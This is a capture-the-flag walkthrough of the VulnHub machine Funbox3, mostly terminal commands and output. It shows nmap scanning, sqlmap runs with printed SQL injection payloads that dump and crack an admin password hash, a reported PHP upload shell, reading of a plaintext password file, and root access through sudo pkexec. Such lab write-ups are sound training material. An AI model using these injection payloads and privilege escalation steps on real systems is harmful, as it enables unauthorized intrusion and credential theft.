---
date: 2025-04-06T17:45:40+08:00
title : 'VulnHub-Funbox3'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.31.17 -p 22,80,33060 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-06 05:48 EDT
Nmap scan report for funbox3 (192.168.31.17)
Host is up (0.00083s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 b2:d8:51:6e:c5:84:05:19:08:eb:c8:58:27:13:13:2f (RSA)
|   256 b0:de:97:03:a7:2f:f4:e2:ab:4a:9c:d9:43:9b:8a:48 (ECDSA)
|_  256 9d:0f:9a:26:38:4f:01:80:a7:a6:80:9d:d1:d4:cf:ec (ED25519)
80/tcp    open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
| http-robots.txt: 1 disallowed entry
|_gym
|_http-server-header: Apache/2.4.41 (Ubuntu)
33060/tcp open  mysqlx  MySQL X protocol listener
MAC Address: 08:00:27:08:FD:8A (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ sqlmap -u "http://192.168.31.17/index.php" \
  --method POST \
  --data="email=11&password=111&login=" \
  -p email \
  --cookie="PHPSESSID=q8uqb0i0svkqf15i0u2uiesdlt" \
  --headers="User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36" \
  --batch \
  --level=5
...
sqlmap identified the following injection point(s) with a total of 3310 HTTP(s) requests:
---
Parameter: email (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: email=11' AND (SELECT 8163 FROM (SELECT(SLEEP(5)))TMpD)-- OjWn&password=111&login=
---
[06:04:39] [INFO] the back-end DBMS is MySQL

$ sqlmap -u "http://192.168.31.17/index.php" \
  --method POST \
  --data="email=11&password=111&login=" \
  -p email \
  --cookie="PHPSESSID=q8uqb0i0svkqf15i0u2uiesdlt" \
  --headers="User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36" \
  --batch \
  --level=5 \
  --dbs
available databases [2]:
[*] crm
[*] information_schema

$ sqlmap -u "http://192.168.31.17/index.php" \
  --method POST \
  --data="email=11&password=111&login=" \
  -p email \
  --cookie="PHPSESSID=q8uqb0i0svkqf15i0u2uiesdlt" \
  --headers="User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36" \
  --batch \
  --level=5 \
  -D crm \
  --tables
Database: crm
[5 tables]
+-----------+
| admin     |
| user      |
| prequest  |
| ticket    |
| usercheck |
+-----------+

$ sqlmap -u "http://192.168.31.17/index.php" \
  --method POST \
  --data="email=11&password=111&login=" \
  -p email \
  --cookie="PHPSESSID=q8uqb0i0svkqf15i0u2uiesdlt" \
  --headers="User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36" \
  --batch \
  --level=5 \
  -D crm \
  -T user \
  --columns
```

这里也有 sql 注入

```text
$ sqlmap -u 'http://192.168.31.17/store/book.php?bookisbn=978-1-484217-26-9' -D store -T admin -C name,pass --dump --batch

[06:38:51] [INFO] resuming back-end DBMS 'mysql'
[06:38:51] [INFO] testing connection to the target URL
you have not declared cookie(s), while server wants to set its own ('PHPSESSID=e5a8i1fgeh0...v9tcps2djb'). Do you want to use those [Y/n] Y
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: bookisbn (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: bookisbn=978-1-484217-26-9' AND 7036=7036 AND 'IDjv'='IDjv

    Type: error-based
    Title: MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)
    Payload: bookisbn=978-1-484217-26-9' AND GTID_SUBSET(CONCAT(0x717a627071,(SELECT (ELT(9784=9784,1))),0x71766a7a71),9784) AND 'Xuny'='Xuny

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: bookisbn=978-1-484217-26-9' AND (SELECT 6454 FROM (SELECT(SLEEP(5)))DEgr) AND 'TqJN'='TqJN

    Type: UNION query
    Title: Generic UNION query (NULL) - 7 columns
    Payload: bookisbn=-9812' UNION ALL SELECT NULL,CONCAT(0x717a627071,0x68736c46436b775848617270627870736967466b506c4d6f516a7a6c4c7669646258524f57494243,0x71766a7a71),NULL,NULL,NULL,NULL,NULL-- -
---
[06:38:51] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 20.10 or 19.10 or 20.04 (eoan or focal)
web application technology: Apache 2.4.41, PHP
back-end DBMS: MySQL >= 5.6
[06:38:51] [INFO] fetching entries of column(s) '`name`,pass' for table 'admin' in database 'store'
[06:38:51] [INFO] recognized possible password hashes in column 'pass'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] N
do you want to crack them via a dictionary-based attack? [Y/n/q] Y
[06:38:51] [INFO] using hash method 'sha1_generic_passwd'
what dictionary do you want to use?
[1] default dictionary file '/usr/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
[2] custom dictionary file
[3] file with list of dictionary files
> 1
[06:38:51] [INFO] using default dictionary
do you want to use common password suffixes? (slow!) [y/N] N
[06:38:51] [INFO] starting dictionary-based cracking (sha1_generic_passwd)
[06:38:51] [INFO] starting 12 processes
[06:38:52] [INFO] cracked password 'admin' for hash 'd033e22ae348aeb5660fc2140aec35850c4da997'
Database: store
Table: admin
[1 entry]
+--------+--------------------------------------------------+
| name   | pass                                             |
+--------+--------------------------------------------------+
| admin  | d033e22ae348aeb5660fc2140aec35850c4da997 (admin) |
+--------+--------------------------------------------------+

[06:38:55] [INFO] table 'store.`admin`' dumped to CSV file '/home/dingtom/.local/share/sqlmap/output/192.168.31.17/dump/store/admin.csv'
[06:38:55] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.31.17'

[*] ending @ 06:38:55 /2025-04-06/
```

上传 php

这里如果报错就删除一些信息，因为这个后端写的有问题

传图片的地方没有做做校验，传上来然后直接就执行了

```text
(remote) www-data@funbox3:/var/www/html/store/bootstrap/img$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@funbox3:/home/tony$ cat password.txt
ssh: yxcvbnmYYY
gym/admin: asdfghjklXXX
/store: admin@admin.com admin

(remote) www-data@funbox3:/home/tony$ su tony
Password:
tony@funbox3:~$ id
uid=1000(tony) gid=1000(tony) groups=1000(tony),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)

tony@funbox3:~$ sudo -l
Matching Defaults entries for tony on funbox3:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User tony may run the following commands on funbox3:
    (root) NOPASSWD: /usr/bin/yelp
    (root) NOPASSWD: /usr/bin/dmf
    (root) NOPASSWD: /usr/bin/whois
    (root) NOPASSWD: /usr/bin/rlogin
    (root) NOPASSWD: /usr/bin/pkexec
    (root) NOPASSWD: /usr/bin/mtr
    (root) NOPASSWD: /usr/bin/finger
    (root) NOPASSWD: /usr/bin/time
    (root) NOPASSWD: /usr/bin/cancel
    (root) NOPASSWD: /root/a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/q/r/s/t/u/v/w/x/y/z/.smile.sh
tony@funbox3:~$ sudo /usr/bin/pkexec /bin/bash

root@funbox3:~# id
uid=0(root) gid=0(root) groups=0(root)

root@funbox3:~# cat root.flag
 __________          ___.                      ___________
\_   _____/_ __  ____\_ |__   _______  ___ /\  \_   _____/____    _________.__.
 |    __)|  |  \/    \| __ \ /  _ \  \/  / \/   |    __)_\__  \  /  ___<   |  |
 |     \ |  |  /   |  \ \_\ (  <_> >    <  /\   |        \/ __ \_\___ \ \___  |
 \___  / |____/|___|  /___  /\____/__/\_ \ \/  /_______  (____  /____  >/ ____|
     \/             \/    \/            \/             \/     \/     \/ \/

Made with ❤ from twitter@0815R2d2. Please, share this on twitter if you want.
```
